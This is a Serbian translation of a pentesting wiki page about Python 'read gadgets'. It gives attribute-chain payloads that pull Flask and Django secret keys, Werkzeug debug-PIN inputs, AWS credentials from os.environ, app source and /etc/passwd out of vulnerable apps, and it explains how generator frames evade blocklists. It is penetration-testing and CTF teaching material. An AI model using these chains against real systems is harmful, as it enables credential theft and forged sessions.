# <span class="translation-source-anchor" id="python-internal-read-gadgets"></span>Python интерни читачки геџети

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Osnovne informacije

Различите рањивости, као што су [**Python форматни стрингови**](bypass-python-sandboxes/index.html#python-format-string) или [**загађење класа**](class-pollution-pythons-prototype-pollution.md), могу вам омогућити да **читате интерне податке Python-а, али не и да извршавате код**. Зато ће тестер пенетрације морати да максимално искористи ове дозволе за читање како би **добио осетљиве привилегије и ескалирао рањивост**.

### <span class="translation-source-anchor" id="flask---read-secret-key"></span>Flask — читање тајног кључа

Главна страница Flask апликације вероватно ће имати глобални објекат **`app`** , у ком је **конфигурисана тајна**.

```python
app = Flask(__name__, template_folder='templates')
app.secret_key = '(:secret:)'
```

У овом случају, овом објекту је могуће приступити помоћу било ког геџета за **приступ глобалним објектима** са странице [**Заобилажење Python сандбокова**](bypass-python-sandboxes/index.html).

Ако се **рањивост налази у другој Python датотеци**, потребан вам је геџет за кретање кроз датотеке до главне датотеке како бисте **приступили глобалном објекту `app.secret_key`** и могли да [**ескалирате привилегије** користећи овај кључ](../../network-services-pentesting/pentesting-web/flask.md#flask-unsign).

Корисни терет попут овог [из овог извештаја](https://ctftime.org/writeup/36082):<sup>[[3]](#references)</sup>

```python
__init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
```

Користите овај корисни терет да **прочитате `app.secret_key`**. Ако вам првобитна грешка омогућава и упис (на пример, загађење класа), исту путању можете користити да бисте га заменили и потписивали Flask колачиће са већим привилегијама.

### <span class="translation-source-anchor" id="werkzeug---machine_id-and-node-uuid"></span>Werkzeug — machine_id и UUID чвора

[**Помоћу ових корисних терета из овог извештаја**](https://vozec.fr/writeups/tweedle-dum-dee/) моћи ћете да приступите вредностима **machine_id** и **uuid** чвора, које су **приватни делови** потребни за [**генерисање Werkzeug PIN-а**](../../network-services-pentesting/pentesting-web/werkzeug.md) и приступ Python конзоли на путањи `/console` ако је **режим отклањања грешака омогућен**:<sup>[[4]](#references)</sup>

```python
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
{ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
```

> [!WARNING]
> Имајте на уму да можете сазнати **локалну путању сервера до датотеке `app.py`** тако што ћете изазвати неку **грешку** на веб-страници, која ће вам **открити путању**.

Ако се рањивост налази у другој Python датотеци, погледајте претходни Flask трик за приступ објектима из главне Python датотеке.

### <span class="translation-source-anchor" id="django---secret_key-and-settings-module"></span>Django — SECRET_KEY и модул подешавања

Django објекат подешавања се кешира у `sys.modules` када се апликација покрене. Само помоћу примитива за читање можете открити **`SECRET_KEY`**, резервне кључеве, акредитиве за базу података или соли за потписивање:

```python
# When DJANGO_SETTINGS_MODULE is set (usual case)
sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY

# Through the global settings proxy
a = sys.modules['django.conf'].settings
(a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
 a.SESSION_ENGINE, a.SESSION_SERIALIZER)
```

Ако се рањиви геџет налази у другом модулу, прво претражите глобалне променљиве:

```python
__init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
```

`SECRET_KEY_FALLBACKS` вреде исто колико и тренутни `SECRET_KEY`: и даље потврђују старе потписане вредности током ротације.<sup>[[1]](#references)</sup>Такође откријте `SESSION_ENGINE` и `SESSION_SERIALIZER` да бисте брзо утврдили да ли је последица само фалсификовање колачића или нешто озбиљније. За детаље о утицају на веб апликацију погледајте [**страницу о тестирању пенетрације Django-а**](../../network-services-pentesting/pentesting-web/django.md).

### <span class="translation-source-anchor" id="module-loader-gadgets---read-source-code-and-files"></span>Геџети учитавача модула — читање изворног кода и датотека

Учитајани Python модули обично задржавају `__loader__`. Учитавачи засновани на датотекама често излажу методе `get_source()` и `get_data()`, које су савршени **примитиви само за читање** ако већ можете да приступите објекту модула, али не и функцији `open()`:

```python
m = __init__.__globals__['sys'].modules['__main__']
m.__loader__.get_source(m.__name__)   # source of app.py / __main__
m.__loader__.get_data(m.__file__)     # raw bytes of the same file
```

Ovo je veoma korisno za izlistavanje **konfiguracionih modula, nacrta, pomoćnih datoteka ili skrivenih ruta** i pronalaženje API ključeva, DSN-ova, putanja do zastavica ili dodatnih ulaznih tačaka za gadžete.

Ako imate samo enumeraciju potklasa, pretražite učitavač po imenu umesto da hardkodirate indeks:

```python
# unbound call: first argument acts as a dummy self
[c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
```

### <span class="translation-source-anchor" id="generator--coroutine-frame-globals"></span>Globalne promenljive okvira generatora / korutine

Ako možete da napravite ili dođete do objekta generatora/korutine, njegov okvir može da otkrije globalne promenljive **bez potrebe za bilo kakvim gadžetom funkcije `__globals__`**. Ovo je korisno protiv filtera koji blokiraju samo imena sa dvostrukom donjom crtom, a zaboravljaju atribute okvira kao što su `gi_frame`, `ag_frame`, `cr_frame` ili `f_globals`:

```python
(_ for _ in ()).gi_frame.f_globals['__builtins__']
(_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
```

Kada dođete do globalnih promenljivih okvira, nastavite kao i kod ostalih gadžeta (`sys.modules`, objekti podešavanja, `os.environ` itd.). Nedavna zaobilaženja sandboxa stalno iznova otkrivaju ovo zato što `gi_frame` i `f_globals` nisu atributi sa dvostrukom donjom crtom i često prolaze kroz naivne liste zabrana.

### <span class="translation-source-anchor" id="environment-variables--cloud-creds-via-loaded-modules"></span>Promenljive okruženja / akreditivi za oblak preko učitanih modula

Mnogi zatvoreni sandboxi i dalje negde uvoze `os` ili `sys`. Možete zloupotrebiti bilo koju dostupnu funkciju `__init__.__globals__` da biste došli do već uvezenog modula `os` i izlistali **promenljive okruženja** koje sadrže API tokene, ključeve za oblak ili zastavice:

```python
# Classic os._wrap_close subclass index may change per version
cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
```

Ako je indeks potklasa filtriran, koristite učitavače:

```python
__loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
```

Promenljive okruženja često su jedine tajne potrebne da bi se od čitanja stiglo do potpunog kompromitovanja (ključevi za IAM u oblaku, URL-ovi baza podataka, ključevi za potpisivanje itd.).

### <span class="translation-source-anchor" id="django-unicorn-class-pollution-cve-2025-24370"></span>Zagađivanje klasa u Django-Unicornu (CVE-2025-24370)

`django-unicorn` ([**GHSA-g9wf-5777-gq43**](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43), pogođene verzije `<0.61.0`) omogućavao je **zagađivanje klasa** putem posebno oblikovanih zahteva za komponente. Putanja svojstva kao što je `__init__.__globals__` mogla je da dođe do globalnih promenljivih modula komponente i uvezenih modula; u bezbednosnom upozorenju prikazano je prepisivanje Django vrednosti `SECRET_KEY` i vrednosti u `os.environ`, a ne eksploatacija samo za čitanje.<sup>[[5]](#references)</sup> Ako zasebna greška omogućava pristup za čitanje istom grafu objekata, te globalne promenljive mogu da otkriju konfiguraciju i akreditive bez potrebe za izvršavanjem koda.

### <span class="translation-source-anchor" id="gadget-collections-for-chaining"></span>Zbirke gadžeta za ulančavanje

Nedavna takmičenja CTF i istraživanja pyjail-a pokazuju pouzdane lance za čitanje koji koriste samo pristup atributima i enumeraciju potklasa. Liste koje održava zajednica, kao što je [**pyjailbreaker**](https://github.com/jailctf/pyjailbreaker), sadrže stotine minimalnih gadžeta koje možete kombinovati da biste od objekata stigli do `__globals__`, `sys.modules` i, na kraju, do osetljivih podataka.<sup>[[2]](#references)</sup> Dajte prednost **pretragama zasnovanim na atributima/imenima** u odnosu na sirove indekse potklasa, jer se položaji `os._wrap_close`, `FileLoader` i `warnings.catch_warnings`, itd. menjaju između verzija Pythona i u zavisnosti od dodatnih uvezenih biblioteka.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Dokumentacija za Django kriptografsko potpisivanje](https://docs.djangoproject.com/en/6.0/topics/signing/)
- [2] [pyjailbreaker – Viki o gadžetima za Python sandbox](https://github.com/jailctf/pyjailbreaker)
- [3] [CTFtime.org / idekCTF 2022 / task manager / rešenje](https://ctftime.org/writeup/36082)
- [4] [Tweedle Dum & Dee – rešenje zadatka FCSC 2023](https://vozec.fr/writeups/tweedle-dum-dee/)
- [5] [Ranjivost zagađivanja klasa u Django-Unicornu, koja može dovesti do RCE-a, XSS-a, DoS-a i zaobilaženja autentifikacije (GHSA-g9wf-5777-gq43)](https://github.com/adamghill/django-unicorn/security/advisories/GHSA-g9wf-5777-gq43)

{{#include ../../banners/hacktricks-training.md}}
